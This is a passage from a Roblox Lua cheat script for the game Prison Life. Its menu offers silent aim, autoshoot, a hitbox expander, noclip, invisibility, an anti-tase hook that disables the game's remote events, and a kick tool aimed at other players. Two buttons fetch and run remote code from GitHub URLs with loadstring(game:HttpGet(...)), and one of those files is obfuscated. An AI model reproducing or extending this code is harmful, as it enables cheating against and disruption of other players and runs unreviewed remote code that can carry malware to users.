        for _, obj in ipairs(Library.ScreenGui:GetDescendants()) do
            if obj:IsA("UICorner") then
                obj.CornerRadius = UDim.new(0, 0)
            end
        end
    end
    if Library.ScreenGui then
        Library.ScreenGui.DescendantAdded:Connect(function(obj)
            if obj:IsA("UICorner") then
                task.defer(function()
                    pcall(function()
                        obj.CornerRadius = UDim.new(0, 0)
                    end)
                end)
            end
        end)
    end
end)
local scriptStartTime = tick()
local function getGreeting()
    local hour = tonumber(os.date("%H"))
    if hour < 12 then
        return "Good Morning"
    elseif hour < 18 then
        return "Good Afternoon"
    else
        return "Good Evening"
    end
end
local function formatUptime(seconds)
    local h = math.floor(seconds / 3600)
    local m = math.floor((seconds % 3600) / 60)
    local s = math.floor(seconds % 60)
    return string.format("%dh %dm %ds", h, m, s)
end
local InfoTabLeft = Tabs.Info.Sides[1]
local InfoTabRight = Tabs.Info.Sides[2]
local InfoTabContainer = InfoTabLeft.Parent
local PROFILE_HEIGHT = 110
local PROFILE_GAP = 10
local ProfileHolder = Instance.new("Frame")
ProfileHolder.Name = "ProfilePanel"
ProfileHolder.BackgroundColor3 = Library.Scheme.BackgroundColor
ProfileHolder.Position = UDim2.fromOffset(1, 2)
ProfileHolder.Size = UDim2.new(1, -2, 0, PROFILE_HEIGHT)
ProfileHolder.Parent = InfoTabContainer
Library:AddToRegistry(ProfileHolder, { BackgroundColor3 = "BackgroundColor" })
local ProfileCorner = Instance.new("UICorner")
ProfileCorner.CornerRadius = UDim.new(0, Library.CornerRadius)
ProfileCorner.Parent = ProfileHolder
table.insert(Library.Corners, ProfileCorner)
Library:AddOutline(ProfileHolder)
local ProfileFrame = Instance.new("Frame")
ProfileFrame.Name = "ProfileFrame"
ProfileFrame.BackgroundTransparency = 1
ProfileFrame.Size = UDim2.new(1, -16, 1, -16)
ProfileFrame.Position = UDim2.fromOffset(8, 8)
ProfileFrame.Parent = ProfileHolder
local HeadshotImage = Instance.new("ImageLabel")
HeadshotImage.Name = "Headshot"
HeadshotImage.BackgroundColor3 = Library:GetBetterColor(Library.Scheme.BackgroundColor, 8)
HeadshotImage.BackgroundTransparency = 0
HeadshotImage.Size = UDim2.fromOffset(80, 80)
HeadshotImage.Position = UDim2.fromOffset(0, 0)
HeadshotImage.Image = ""
HeadshotImage.Parent = ProfileFrame
Library:AddToRegistry(HeadshotImage, {
    BackgroundColor3 = function()
        return Library:GetBetterColor(Library.Scheme.BackgroundColor, 8)
    end,
})
local HeadshotCorner = Instance.new("UICorner")
HeadshotCorner.CornerRadius = UDim.new(0, 12)
HeadshotCorner.Parent = HeadshotImage
task.spawn(function()
    local ok, content = pcall(function()
        return Players:GetUserThumbnailAsync(player.UserId, Enum.ThumbnailType.HeadShot, Enum.ThumbnailSize.Size420x420)
    end)
    if ok and content then
        HeadshotImage.Image = content
    end
end)
local GreetingLabel = Instance.new("TextLabel")
GreetingLabel.Name = "GreetingLabel"
GreetingLabel.BackgroundTransparency = 1
GreetingLabel.Position = UDim2.fromOffset(92, 2)
GreetingLabel.Size = UDim2.new(1, -92, 0, 26)
GreetingLabel.Font = Enum.Font.GothamBold
GreetingLabel.TextSize = 18
GreetingLabel.TextXAlignment = Enum.TextXAlignment.Left
GreetingLabel.TextColor3 = Library.Scheme.FontColor
GreetingLabel.Text = getGreeting() .. ", " .. player.Name .. "!"
GreetingLabel.Parent = ProfileFrame
Library:AddToRegistry(GreetingLabel, { TextColor3 = "FontColor" })
local ExecutorName = "Unknown"
pcall(function()
    if identifyexecutor then
        ExecutorName = identifyexecutor()
    end
end)
local InfoDetailsLabel = Instance.new("TextLabel")
InfoDetailsLabel.Name = "InfoDetailsLabel"
InfoDetailsLabel.BackgroundTransparency = 1
InfoDetailsLabel.Position = UDim2.fromOffset(92, 30)
InfoDetailsLabel.Size = UDim2.new(1, -92, 0, 60)
InfoDetailsLabel.Font = Enum.Font.Gotham
InfoDetailsLabel.TextSize = 13
InfoDetailsLabel.TextXAlignment = Enum.TextXAlignment.Left
InfoDetailsLabel.TextYAlignment = Enum.TextYAlignment.Top
InfoDetailsLabel.TextColor3 = Color3.fromRGB(180, 180, 180)
InfoDetailsLabel.RichText = true
InfoDetailsLabel.Text = "• Executor: " .. ExecutorName .. " • Map: Prison Life " .. "• Time: " .. os.date("%I:%M %p")
InfoDetailsLabel.Parent = ProfileFrame
local function RepositionInfoSides()
    local Offset = PROFILE_HEIGHT + PROFILE_GAP
    InfoTabLeft.Position = UDim2.new(0, 0, 0, Offset)
    InfoTabLeft.Size = UDim2.new(0.5, -3, 1, -Offset)

    InfoTabRight.Position = UDim2.new(1, 0, 0, Offset)
    InfoTabRight.Size = UDim2.new(0.5, -3, 1, -Offset)
end
RepositionInfoSides()

function Tabs.Info:RefreshSides()
    RepositionInfoSides()
end
local UpdatesBox = Tabs.Info:AddLeftGroupbox("Updates", "bell")

UpdatesBox:AddLabel("pwison scwipt updates", true)
UpdatesBox:AddLabel("[ Latest ]" .."- Added Lighting Toggle" .." Toggle game brightness on/off" .. " - Added Feature Snapshot to Feedback" .. " Reports all active settings on send" .." - Updated Feedback Webhook" ..
    "- Shortened UI window size" ..
    "[ Previous ]" ..
    "- Added Invisible" .. "- Added Anti-Invisible" .." - Some Bugs Fixed" .." - Added Teleport Criminal Base" .." - Added Teleport Frontwall" .." - Improved Get Weapons System" .." - Added Anti Sit" .." - Added Korblox Visual" ..
    " - Added Headless Visual" .." - Added CoD Kaboom Hitsound" .." - Added Creepy Bell Hitsound" .. " - Added You are a Idiot Killsound" .." - Added Creepy Bell Killsound" .." - Added Vine Boom Killsound" .." - Added RDR2 Low Honor Killsound" .." - Added Get Out Killsound" ..
    " - Added Diahrrea Sound Killsound" ..
    " - Added Goku Prowler Killsound" ..
    " - Added iPhone Ding Killsound" ..
    " - Added Bark Fart Killsound" ..
    " - Added Enrique Killsound" ..
    " - Added Fatality 2 Killsound" ..
    " - Added Weapon Textures",
    true
)

local ServerStatsBox = Tabs.Info:AddRightGroupbox("Server Stats", "info")

local regionCode = "Unknown"
pcall(function()
    regionCode = game:GetService("LocalizationService"):GetCountryRegionForPlayerAsync(player)
end)

local ServerStatsLabel = ServerStatsBox:AddLabel("Region: " .. regionCode .. " Country: " .. regionCode .. " Uptime: " .. formatUptime(tick() - scriptStartTime), true)

task.spawn(function()
    while task.wait(1) do
        pcall(function()
            ServerStatsLabel:SetText("Region: " .. regionCode .. " Country: " .. regionCode .. " Uptime: " .. formatUptime(tick() - scriptStartTime))
        end)
    end
end)
do
    local ToggleGui = Instance.new("ScreenGui")
    ToggleGui.Name = "ToggleGui"
    ToggleGui.ResetOnSpawn = false
    ToggleGui.DisplayOrder = 999
    ToggleGui.Parent = player:WaitForChild("PlayerGui")

    local Btn = Instance.new("ImageButton")
    Btn.Name = "ToggleBtn"
    Btn.Image = "rbxassetid://86155014390461"
    Btn.Size = UDim2.fromOffset(32, 32)
    Btn.Position = UDim2.fromOffset(8, 8)
    Btn.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
    Btn.BorderSizePixel = 0
    Btn.ScaleType = Enum.ScaleType.Fit
    Btn.Parent = ToggleGui

    local Stroke = Instance.new("UIStroke")
    Stroke.Color = Color3.fromRGB(55, 55, 55)
    Stroke.Thickness = 1
    Stroke.Parent = Btn

    Library:MakeDraggable(Btn, Btn, true)

    Btn.MouseButton1Click:Connect(function()
        Library:Toggle()
    end)
end
local GetWeaponsBox = Tabs.Teleports:AddLeftGroupbox("Get Weapons broken i think", "sword")

GetWeaponsBox:AddDropdown("GetWeaponsList", {
    Values = {"MP5", "AK-47", "M4A1", "FAL", "Remington 870", "M700"},
    Multi = true,
    Text = "Select Weapons to Get",
    Tooltip = "Choose which weapons you want to receive",
    Callback = function(Value)
        local list = {}
        for name, selected in pairs(Value or {}) do
            if selected then
                table.insert(list, name)
            end
        end
        getgenv().SilentAimSettings.GetWeaponsList = list
    end,
})

GetWeaponsBox:AddButton({
    Text = "Get Weapons (broken?)",
    Func = function()
        if getgenv().GetWeapons then
            getgenv().GetWeapons()
        end
    end,
})

GetWeaponsBox:AddDivider()

GetWeaponsBox:AddCheckbox("AutoGetWeapons", {
    Text = "Auto get Weapons",
    Default = false,
    Callback = function(v)
        getgenv().SilentAimSettings.AutoGetWeapons = v
    end,
})
local PlayerSettingsBox = Tabs.Teleports:AddLeftGroupbox("Misc", "sliders")
PlayerSettingsBox:AddCheckbox("Noclip", {
    Text = "Noclip",
    Tooltip = "Allows you to walk through walls and objects",
    Default = false,
    Callback = function(v)
        getgenv().SetNoclipEnabled(v)
    end,
})
PlayerSettingsBox:AddCheckbox("InfiniteJump", {
    Text = "Infinite Jump",
    Tooltip = "Allows you to jump infinitely in the air",
    Default = false,
    Callback = function(v)
        getgenv().SetInfiniteJumpEnabled(v)
    end,
})
PlayerSettingsBox:AddCheckbox("InfiniteStamina", {
    Text = "Infinite Stamina",
    Tooltip = "Disables the jump cooldown",
    Default = false,
    Callback = function(v)
        getgenv().SilentAimSettings.InfiniteStamina = v
    end,
})
PlayerSettingsBox:AddCheckbox("WalkSpeedEnabled", {
    Text = "Speed Changer",
    Tooltip = "Enable custom character walk speed",
    Default = false,
    Callback = function(v)
        getgenv().SilentAimSettings.WalkSpeedEnabled = v
        if not v then
            local char = player.Character
            local hum = char and char:FindFirstChildOfClass("Humanoid")
            if hum then
                hum.WalkSpeed = 16
            end
        end
    end,
})
PlayerSettingsBox:AddSlider("WalkSpeed", {
    Text = "Walk Speed",
    Tooltip = "Character movement speed (default 16)",
    Default = 16,
    Min = 16,
    Max = 200,
    Rounding = 0,
    Callback = function(Value)
        getgenv().SilentAimSettings.WalkSpeed = Value
    end,
})
PlayerSettingsBox:AddCheckbox("Invisible", {
    Text = "Invisible",
    Default = false,
    Callback = function(v)
        getgenv().SetInvisibleEnabled(v)
    end,
})
PlayerSettingsBox:AddCheckbox("AntiInvisible", {
    Text = "Anti-Invisible",
    Default = false,
    Callback = function(v)
        getgenv().SetAntiInvisibleEnabled(v)
    end,
})
PlayerSettingsBox:AddCheckbox("Korblox", {
    Text = "Korblox",
    Default = false,
    Callback = function(v)
        getgenv().SetKorbloxEnabled(v)
    end,
})
PlayerSettingsBox:AddCheckbox("Headless", {
    Text = "Headless",
    Default = false,
    Callback = function(v)
        getgenv().SetHeadlessEnabled(v)
    end,
})
PlayerSettingsBox:AddButton({
    Text = "Kick (MOK!)",
    Tooltip = "Feat: kerax, zombie",
    Callback = function()
        loadstring(game:HttpGet("https://raw.githubusercontent.com/rex-rbx/woofwoof/refs/heads/main/newkickmok.luau"))()
    end
})
PlayerSettingsBox:AddButton({
    Text = "Ray Admin (RUN BEFORE MOK!!!) i think ye",
    Tooltip = "Feat: kerax, zombie",
    Callback = function()
		loadstring(game:HttpGet("https://raw.githubusercontent.com/ray137137173713713/kx2027/refs/heads/main/kxcrack_polsec-obfuscated.lua"))()
    end
})
PlayerSettingsBox:AddCheckbox("CameraFOVEnabled", {
    Text = "Enable Camera FOV",
    Tooltip = "Enables custom camera FOV, otherwise uses the game's default",
    Default = false,
    Callback = function(v)
        getgenv().SilentAimSettings.CameraFOVEnabled = v
    end,
})

PlayerSettingsBox:AddSlider("CameraFOV", {
    Text = "Camera FOV",
    Tooltip = "Changes camera FOV",
    Default = 70,
    Min = 30,
    Max = 120,
    Rounding = 0,
    Callback = function(Value)
        getgenv().SilentAimSettings.CameraFOV = Value
        workspace.CurrentCamera.FieldOfView = Value
    end,
})

PlayerSettingsBox:AddSlider("SpinbotSpeed", {
    Text = "Spinbot",
    Tooltip = "Spins your character at the chosen speed.",
    Default = 0,
    Min = 0,
    Max = 250,
    Rounding = 1,
    Callback = function(Value)
        getgenv().SilentAimSettings.SpinbotSpeed = Value
    end,
})

PlayerSettingsBox:AddDivider()

PlayerSettingsBox:AddButton({
    Text = "Activate Anti-Tase",
    Func = function()
        local ReplicatedStorage = game:GetService("ReplicatedStorage")
        local remote = nil
        pcall(function()
            remote = ReplicatedStorage:WaitForChild("GunRemotes", 5):WaitForChild("PlayerTased", 5)
        end)

        task.spawn(function()
            while true do
                if remote then
                    local ok, connections = pcall(getconnections, remote.OnClientEvent)
                    if ok then
                        for _, conn in connections do
                            conn:Disable()
                        end
                    end
                end
                task.wait(0.5)
            end
        end)
        
        Library:Notify({ Title = "Anti-Tase", Text = "Anti-Tase enabled️" })
    end,
})
local EnvironmentBox = Tabs.Teleports:AddLeftGroupbox("Environment", "trees")

EnvironmentBox:AddLabel("World appearance settings", true)

local EnvironmentTabbox = EnvironmentBox:AddTabbox()
local EnvironmentNetworkTab = EnvironmentTabbox:AddTab("World Gradient")
local EnvironmentCloudTab   = EnvironmentTabbox:AddTab("Skybox")
local WorldGradientEnabled = false
local DefaultAmbient = game:GetService("Lighting").Ambient
local DefaultOutdoorAmbient = game:GetService("Lighting").OutdoorAmbient
local CurrentGradientColor = Color3.fromRGB(255, 255, 255)
local CurrentOutdoorGradient = Color3.fromRGB(255, 255, 255)
local LightingEnabled = true
local DefaultBrightness = game:GetService("Lighting").Brightness
local DefaultClockTime = game:GetService("Lighting").ClockTime
EnvironmentNetworkTab:AddCheckbox("LightingToggle", {
    Text = "Lighting",
    Tooltip = "Toggle game lighting on or off",
    Default = true,
    Callback = function(v)
        LightingEnabled = v
        local Lighting = game:GetService("Lighting")
        if v then
            Lighting.Brightness = DefaultBrightness
            Lighting.ClockTime = DefaultClockTime
        else
            Lighting.Brightness = 0
            Lighting.ClockTime = 0
        end
    end,
})
EnvironmentNetworkTab:AddDivider()
EnvironmentNetworkTab:AddCheckbox("WorldGradient", {
    Text = "World Gradient",
    Tooltip = "Enables custom world gradient colors",
    Default = false,
    Callback = function(v)
        WorldGradientEnabled = v
        if v then
            game:GetService("Lighting").Ambient = CurrentGradientColor
            game:GetService("Lighting").OutdoorAmbient = CurrentOutdoorGradient
        else
            game:GetService("Lighting").Ambient = DefaultAmbient
            game:GetService("Lighting").OutdoorAmbient = DefaultOutdoorAmbient
        end
    end,
})
EnvironmentNetworkTab:AddLabel("Gradient Color"):AddColorPicker("GradientColor", {
    Default = Color3.fromRGB(255, 255, 255),
    Title = "Gradient Color",
    Text = "Gradient Color",
    Tooltip = "Sets the world gradient color",
    Callback = function(Value)
        CurrentGradientColor = Value
        if WorldGradientEnabled then
            game:GetService("Lighting").Ambient = Value
        end
    end,
})
EnvironmentNetworkTab:AddLabel("Outdoor Gradient"):AddColorPicker("OutdoorGradient", {
    Default = Color3.fromRGB(255, 255, 255),
    Title = "Outdoor Gradient",
    Text = "Outdoor Gradient",
    Tooltip = "Sets the outdoor gradient color",
    Callback = function(Value)
        CurrentOutdoorGradient = Value
        if WorldGradientEnabled then
            game:GetService("Lighting").OutdoorAmbient = Value
        end
    end,
})
EnvironmentNetworkTab:AddDivider()
EnvironmentNetworkTab:AddCheckbox("RemoveFog", {
    Text = "Remove Fog",
    Tooltip = "Removes the fog from the game",
    Default = false,
    Callback = function(v)
        if v then
            game:GetService("Lighting").FogEnd = 100000
            game:GetService("Lighting").FogStart = 100000
        else
            game:GetService("Lighting").FogEnd = 5000
            game:GetService("Lighting").FogStart = 500
        end
    end,
}):AddColorPicker("FogColor", {
    Default = Color3.fromRGB(100, 100, 100),
    Title = "Fog Color",
    Text = "Fog Color",
    Tooltip = "Choose the fog color",
    Callback = function(Value)
        setFogColorRGB(Value)
    end,
})
local CustomSkyboxEnabled = false
local CurrentSkybox = "None"
EnvironmentCloudTab:AddCheckbox("CustomSkybox", {
    Text = "Custom Skybox",
    Tooltip = "Enables applying a custom skybox",
    Default = false,
    Callback = function(v)
        CustomSkyboxEnabled = v
        if v then
            setSkybox(CurrentSkybox)
        else
            setSkybox("None")
        end
    end,
})
EnvironmentCloudTab:AddDropdown("Skyboxes", {
    Values = {"None", "Gray Skybox", "2knw & Donk666 Skybox", "Snow Skybox", "Cartoon Skybox", "Lince Skybox", "Red Skybox", "Slam Skybox", "Green Eyeball Skybox", "Morioh Skybox", "Rainy Skybox", "Rusk1ddski Skybox"},
    Default = "None",
    Text = "Skyboxes",
    Tooltip = "Choose your skybox",
    Callback = function(Value)
        CurrentSkybox = Value
        if CustomSkyboxEnabled then
            setSkybox(Value)
        end
    end,
})
local playerOptions = {"Select a player..."}
for _, plr in ipairs(Players:GetPlayers()) do
    if plr ~= player then
        table.insert(playerOptions, plr.Name)
    end
end
local viewPlayerOptions = {"Select a player..."}
for _, plr in ipairs(Players:GetPlayers()) do
    if plr ~= player then
        table.insert(viewPlayerOptions, plr.Name)
    end
end
local SPECTATE_PLAYER = nil
local spectateConnection = nil
local function stopSpectate()
    if spectateConnection then
        spectateConnection:Disconnect()
        spectateConnection = nil
    end
    if player.Character then
        local humanoid = player.Character:FindFirstChildOfClass("Humanoid")
        if humanoid then
            workspace.CurrentCamera.CameraSubject = humanoid
        end
    end
end
local function startSpectate(targetName)
    if spectateConnection then
        spectateConnection:Disconnect()  
        spectateConnection = nil
    end
    local target = Players:FindFirstChild(targetName)
    if not target or not target.Character then return end
    local humanoid = target.Character:FindFirstChildOfClass("Humanoid")
    if not humanoid then return end
    workspace.CurrentCamera.CameraSubject = humanoid
    spectateConnection = RunService.RenderStepped:Connect(function()
        if target and target.Character then
            local hum = target.Character:FindFirstChildOfClass("Humanoid")
            if hum and hum.Health > 0 then
                workspace.CurrentCamera.CameraSubject = hum
            end
        end
    end)
end
local AimbotLeftBox = Tabs.Aimbot:AddLeftGroupbox("Aim Settings", "crosshair")
AimbotLeftBox:AddCheckbox("SilentAim", {
    Text = "Silent Aim",
    Tooltip = "Silent Aim method by 7zz",
    Default = true,
    Callback = function(v)
        getgenv().SilentAimSettings.Enabled = v
    end,
})
AimbotLeftBox:AddCheckbox("Autoshoot", {
    Text = "Autoshoot",
    Tooltip = "Automatically fires when Silent Aim has a locked target",
    Default = false,
    Callback = function(v)
        getgenv().SilentAimSettings.Autoshoot = v
    end,
})
AimbotLeftBox:AddCheckbox("WallCheck", {
    Text = "Wall Check",
    Tooltip = "Ignore Players behind Walls",
    Default = true,
    Callback = function(v)
        getgenv().SilentAimSettings.VisibleCheck = v
    end,
})
AimbotLeftBox:AddCheckbox("TeamCheck", {
    Text = "Team Check",
    Tooltip = "Ignore Players on your Team",
    Default = true,
    Callback = function(v)
        getgenv().SilentAimSettings.TeamCheck = v
    end,
})
AimbotLeftBox:AddCheckbox("FriendCheck", {
    Text = "Friend Check",
    Tooltip = "Ignore your Friends",
    Default = true,
    Callback = function(v)
        getgenv().SilentAimSettings.FriendCheck = v
    end,
})
AimbotLeftBox:AddCheckbox("ForceFieldCheck", {
    Text = "ForceField Check",
    Tooltip = "Ignore players who currently have a ForceField",
    Default = true,
    Callback = function(v)
        getgenv().SilentAimSettings.ForceFieldCheck = v
    end,
})
local AutoshootWarningLabel = AimbotLeftBox:AddLabel("Note: Autoshot is not compatible with Hitchance", true)
do
    local warningInstance = AutoshootWarningLabel.Holder and AutoshootWarningLabel.Holder:FindFirstChildOfClass("TextLabel")
    if warningInstance then
        warningInstance.TextColor3 = Color3.fromRGB(255, 70, 70)
    end
end
AimbotLeftBox:AddDivider()
AimbotLeftBox:AddDropdown("TargetTeams", {
    Values = {"Inmates", "Guards", "Criminals"},
    Multi = true,
    Text = "Target Teams",
    Tooltip = "Selected teams are the ones Silent Aim will target (deselect a team to ignore it)",
    Callback = function(Value)
        getgenv().SilentAimSettings.TargetTeams = Value or {}
    end,
})
Options.TargetTeams:SetValue({ Inmates = true, Guards = true, Criminals = true })
local lastTargetModeSelection = { ["Manual"] = true }
local updateInProgress = false
AimbotLeftBox:AddDropdown("TargetMode", {
    Values = {"Manual", "🔗 Trespass", "💢 Hostile"},
    Multi = true,
    Default = { ["Manual"] = true },
    Text = "Target Mode",
    Tooltip = "Manual grabs any valid player. Trespass/Hostile restrict targeting to inmates flagged as such (can combine both, but not with Manual)",
    Callback = function(Value)
        if updateInProgress then return end
        updateInProgress = true
        
        task.defer(function()
            Value = Value or {}

            local wasManual = lastTargetModeSelection["Manual"]
            local isManual = Value["Manual"]
            local isTrespass = Value["🔗 Trespass"]
            local isHostile = Value["💢 Hostile"]

            local manualJustSelected = isManual and not wasManual

            local finalValue = {}

            if manualJustSelected then
                finalValue = { ["Manual"] = true }
            elseif isTrespass or isHostile then
                if isTrespass then finalValue["🔗 Trespass"] = true end
                if isHostile then finalValue["💢 Hostile"] = true end
            else
                finalValue = { ["Manual"] = true }
            end

            lastTargetModeSelection = finalValue

            getgenv().SilentAimSettings.TrespassCheck = finalValue["🔗 Trespass"] == true
            getgenv().SilentAimSettings.HostileCheck = finalValue["💢 Hostile"] == true

            Options.TargetMode:SetValue(finalValue)
            updateInProgress = false
        end)
    end,
})
local targetOptions = {}
for _, plr in ipairs(Players:GetPlayers()) do
    if plr ~= player then
        table.insert(targetOptions, plr.Name)
    end
end
AimbotLeftBox:AddDropdown("AimMode", {
    Values = {"FOV", "Distance"},
    Default = "FOV",
    Text = "Targeting Mode",
    Tooltip = "FOV: Locks on players within FOV radius | Distance: Locks on closest visible player",
    Callback = function(Value)
        getgenv().SilentAimSettings.AimMode = Value
    end,
})
AimbotLeftBox:AddDropdown("TargetPart", {
    Values = {"Head", "Torso", "Left Arm", "Right Arm", "Left Leg", "Right Leg", "HumanoidRootPart", "Random"},
    Default = "HumanoidRootPart",
    Text = "Target Part",
    Tooltip = "Choose which body part the Silent Aim will lock onto. Random cycles part every 0.5s",
    Callback = function(Value)
        getgenv().SilentAimSettings.TargetPart = Value
    end,
})
local HitboxExpanderBox = Tabs.Aimbot:AddLeftGroupbox("Hitbox Expander", "maximize-2")
HitboxExpanderBox:SetDescription("Enlarges player hitboxes")
HitboxExpanderBox:AddCheckbox("EnableHitboxExpander", {
    Text = "Enable Hitbox Expander",
    Default = false,
    Callback = function(v)
        getgenv().SilentAimSettings.HitboxExpanderEnabled = v
    end,
})
HitboxExpanderBox:AddCheckbox("HitboxTeamCheck", {
    Text = "Team Check",
    Default = true,
    Callback = function(v)
        getgenv().SilentAimSettings.HitboxTeamCheck = v
    end,
})
HitboxExpanderBox:AddSlider("HitboxSize", {
    Text = "Hitbox Size",
    Default = 1,
    Min = 1,
    Max = 15,
    Rounding = 0,
    Callback = function(Value)
        getgenv().SilentAimSettings.HitboxSize = Value
    end,
})
HitboxExpanderBox:AddSlider("HitboxTransparency", {
    Text = "Hitbox Transparency",
    Default = 0.5,
    Min = 0,
    Max = 1,
    Rounding = 1,
    Callback = function(Value)
        getgenv().SilentAimSettings.HitboxTransparency = Value
    end,
})
HitboxExpanderBox:AddDropdown("HitboxShape", {
    Values = {"Box", "Ball"},
    Default = "Box",
    Text = "Hitbox Shape",
    Callback = function(Value)
        getgenv().SilentAimSettings.HitboxShape = Value
    end,
})
local AimbotMidBox = Tabs.Aimbot:AddLeftGroupbox("Smoothing & Accuracy", "target")
AimbotMidBox:AddSlider("SilentAimRange", {
    Text = "Silent Aim Range",
    Tooltip = "Color of the highlight when a player is your target",
    Default = 500,
    Min = 30,
    Max = 2000,
    Rounding = 0,
    Callback = function(Value)
        getgenv().SilentAimSettings.SilentAimRange = Value
    end,
})
AimbotMidBox:AddSlider("Smoothing", {
    Text = "Smoothing",
    Default = 0,
    Min = 0,
    Max = 1,
    Rounding = 1,
    Callback = function(Value)
        getgenv().SilentAimSettings.Smoothing = Value
    end,
})
AimbotMidBox:AddSlider("HitChance", {
    Text = "Hit Chance",
    Default = 100,
    Min = 0,
    Max = 100,
    Rounding = 1,
    Callback = function(Value)
        getgenv().SilentAimSettings.HitChance = Value
    end,
})
local FOVBox = Tabs.Aimbot:AddRightGroupbox("Settings", "settings")
local FOVIconTabbox = FOVBox:AddTabbox()
local FOVEyeTab   = FOVIconTabbox:AddTab("FOV Circle")
local FOVUsersTab = FOVIconTabbox:AddTab("Target List")
FOVEyeTab:AddCheckbox("HideFOV", {
    Text = "Show FOV Circle",
    Default = true,
    Callback = function(v)
        toggleFOVCircle(not v)
    end,
}):AddColorPicker("FOVColor", {
    Default = Color3.fromRGB(255, 255, 255),
    Title = "FOV Color",
    Text = "FOV Color",
    Tooltip = "Choose the FOV circle color",
    Callback = function(Value)
        setFOVColorRGB(Value)
    end,
})
FOVEyeTab:AddSlider("FOVSize", {
    Text = "FOV Circle Radius",
    Default = 100,
    Min = 30,
    Max = 500,
    Rounding = 0,
    Callback = function(Value)
        getgenv().SilentAimSettings.FOVRadius = Value
    end,
})
FOVUsersTab:AddDropdown("TargetOn", {
    Values = targetOptions,
    Default = 1,
    Text = "Target On",
    Tooltip = "Select specific players to target",
    Multi = true,
    AllowNull = true,
    Callback = function(Value)
        local list = {}
        for name, selected in pairs(Value or {}) do
            if selected then
                table.insert(list, name)
            end
        end
        getgenv().SilentAimSettings.TargetOnPlayer = list
    end,
})
FOVUsersTab:AddButton({
    Text = "Reset Target",
    Func = function()
        getgenv().SilentAimSettings.TargetOnPlayer = {}
        local newOptions = {}
        for _, plr in ipairs(Players:GetPlayers()) do
            if plr ~= player then
                table.insert(newOptions, plr.Name)
            end
        end
        Options.TargetOn:SetValues(newOptions)
        Options.TargetOn:SetValue({})
    end,
})
FOVUsersTab:AddDropdown("IgnoreTarget", {
    Values = targetOptions,
    Default = 1,
    Text = "Ignore Target",
    Tooltip = "Select players to completely ignore",
    Multi = true,
    AllowNull = true,
    Callback = function(Value)
        local list = {}
        for name, selected in pairs(Value or {}) do
            if selected then
                table.insert(list, name)
            end
        end
        getgenv().SilentAimSettings.IgnoreTargets = list
    end,
})
FOVUsersTab:AddButton({
    Text = "Reset Ignore List",
    Func = function()
        getgenv().SilentAimSettings.IgnoreTargets = {}
        local newOptions = {}
        for _, plr in ipairs(Players:GetPlayers()) do
            if plr ~= player then
                table.insert(newOptions, plr.Name)
            end
        end
        Options.IgnoreTarget:SetValues(newOptions)
        Options.IgnoreTarget:SetValue({})
    end,
})
local FastSwitchOnColor = Color3.fromRGB(150, 199, 150)

local FastSwitchButton = Instance.new("TextButton")
FastSwitchButton.Name = "FastSwitchButton"
FastSwitchButton.AutoButtonColor = false
FastSwitchButton.BackgroundColor3 = Library.Scheme.MainColor
FastSwitchButton.Position = UDim2.fromOffset(6, 52)
FastSwitchButton.Size = UDim2.fromOffset(130, 32)
FastSwitchButton.Text = "Fast Switch: OFF"
FastSwitchButton.TextColor3 = Library.Scheme.FontColor
FastSwitchButton.Font = Enum.Font.Gotham
FastSwitchButton.TextSize = 14
FastSwitchButton.ZIndex = 10
FastSwitchButton.Visible = false
FastSwitchButton.Parent = Library.ScreenGui

local FastSwitchButtonCorner = Instance.new("UICorner")
FastSwitchButtonCorner.CornerRadius = UDim.new(0, Library.CornerRadius)
FastSwitchButtonCorner.Parent = FastSwitchButton
table.insert(Library.Corners, FastSwitchButtonCorner)

Library:AddOutline(FastSwitchButton)
Library:MakeDraggable(FastSwitchButton, FastSwitchButton, true)

if not table.find(Library.DraggableElements, FastSwitchButton) then
    table.insert(Library.DraggableElements, FastSwitchButton)
end

local function updateFastSwitchButtonVisual()
    local enabled = getgenv().SilentAimSettings.GunSwitchEnabled
    FastSwitchButton.Text = enabled and "Fast Switch: ON" or "Fast Switch: OFF"

    if enabled then
        FastSwitchButton.BackgroundColor3 = FastSwitchOnColor
        Library:AddToRegistry(FastSwitchButton, { TextColor3 = "FontColor" })
    else
        FastSwitchButton.BackgroundColor3 = Library.Scheme.MainColor
        Library:AddToRegistry(FastSwitchButton, {
            BackgroundColor3 = "MainColor",
            TextColor3 = "FontColor",
        })
    end
end

local FastSwitchLockedPosition = nil
local FastSwitchPositionConnection = nil

local function setFastSwitchLocked(locked)
    if locked then
        FastSwitchLockedPosition = FastSwitchButton.Position
        if not FastSwitchPositionConnection then
            FastSwitchPositionConnection = FastSwitchButton:GetPropertyChangedSignal("Position"):Connect(function()
                if FastSwitchLockedPosition then
                    FastSwitchButton.Position = FastSwitchLockedPosition
                end
            end)
        end
    else
        if FastSwitchPositionConnection then
            FastSwitchPositionConnection:Disconnect()
            FastSwitchPositionConnection = nil
        end
        FastSwitchLockedPosition = nil
    end
end

local FASTSWITCH_CLICK_THRESHOLD = 0.35
local FastSwitchHoldMode = false

FastSwitchButton.InputBegan:Connect(function(Input)
    if Input.UserInputType ~= Enum.UserInputType.MouseButton1 and Input.UserInputType ~= Enum.UserInputType.Touch then
        return
    end

    if FastSwitchHoldMode then
        getgenv().ToggleGunSwitch(true)
        updateFastSwitchButtonVisual()

        local Changed
        Changed = Input.Changed:Connect(function()
            if Input.UserInputState ~= Enum.UserInputState.End and Input.UserInputState ~= Enum.UserInputState.Cancel then
                return
            end

            getgenv().ToggleGunSwitch(false)
            updateFastSwitchButtonVisual()

            if Changed and Changed.Connected then
                Changed:Disconnect()
                Changed = nil
            end
        end)
        return
    end

    local Start = tick()
    local Changed
    Changed = Input.Changed:Connect(function()
        if Input.UserInputState ~= Enum.UserInputState.End then
            return
        end

        local IsLikelyDragging = tick() - Start > FASTSWITCH_CLICK_THRESHOLD
        if not IsLikelyDragging then
            local newState = not getgenv().SilentAimSettings.GunSwitchEnabled
            getgenv().ToggleGunSwitch(newState)
            updateFastSwitchButtonVisual()
        end

        if Changed and Changed.Connected then
            Changed:Disconnect()
            Changed = nil
        end
    end)
end)

-- ============ VEHICLE FLY BUTTON ============
local VehicleFlyOnColor = Color3.fromRGB(150, 199, 150)

local VehicleFlyButton = Instance.new("TextButton")
VehicleFlyButton.Name = "VehicleFlyButton"
VehicleFlyButton.AutoButtonColor = false
VehicleFlyButton.BackgroundColor3 = Library.Scheme.MainColor
VehicleFlyButton.Position = UDim2.fromOffset(6, 90)
VehicleFlyButton.Size = UDim2.fromOffset(130, 32)
VehicleFlyButton.Text = "Vehicle Fly: OFF"
VehicleFlyButton.TextColor3 = Library.Scheme.FontColor
